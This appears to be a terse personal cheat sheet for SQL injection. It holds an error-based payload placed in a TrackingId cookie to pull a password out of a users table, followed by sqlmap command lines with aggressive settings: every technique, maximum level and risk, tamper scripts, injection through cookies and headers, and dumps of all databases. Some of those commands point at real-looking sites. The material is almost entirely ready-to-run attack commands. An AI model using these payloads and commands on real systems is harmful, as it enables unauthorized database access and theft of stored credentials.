# inj0.2(

TrackingId=' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--;

```bash
sqlmap -u "https://example.com/file.ashx?id=*&name=oajof&age=xxx" -p id    --technique=BEUSTQ --dbs

sqlmap  -r request.txt  --batch --random-agent --tamper=space2comment --drop-set-cookie --banner --threads 10 --dbs

sqlmap -u "https://google.com?offset=1" -p offset --level 5 --risk 3 --dbms=MySQL --hostname --test-filter="MySQL >= 5.0.12 stacked queries
```

--ignore-code 500

check cookies , user-agent- x-forwarde-for , host

```bash
sqlmap -u https://hossamshady11.github.io --headers="Cookie: *" -H "x-forwarded-for: *" -H "x-forwarded-Host: *"
```

--cookie="id=*" --dump-all
---

```bash
sqlmap techniques :
```

B: Boolean-based blind
E: Error-based
U: Union query-based
S: Stacked queries
T: Time-based blind
Q: Inline queries
---
to use all => --technique=BEUSTQ
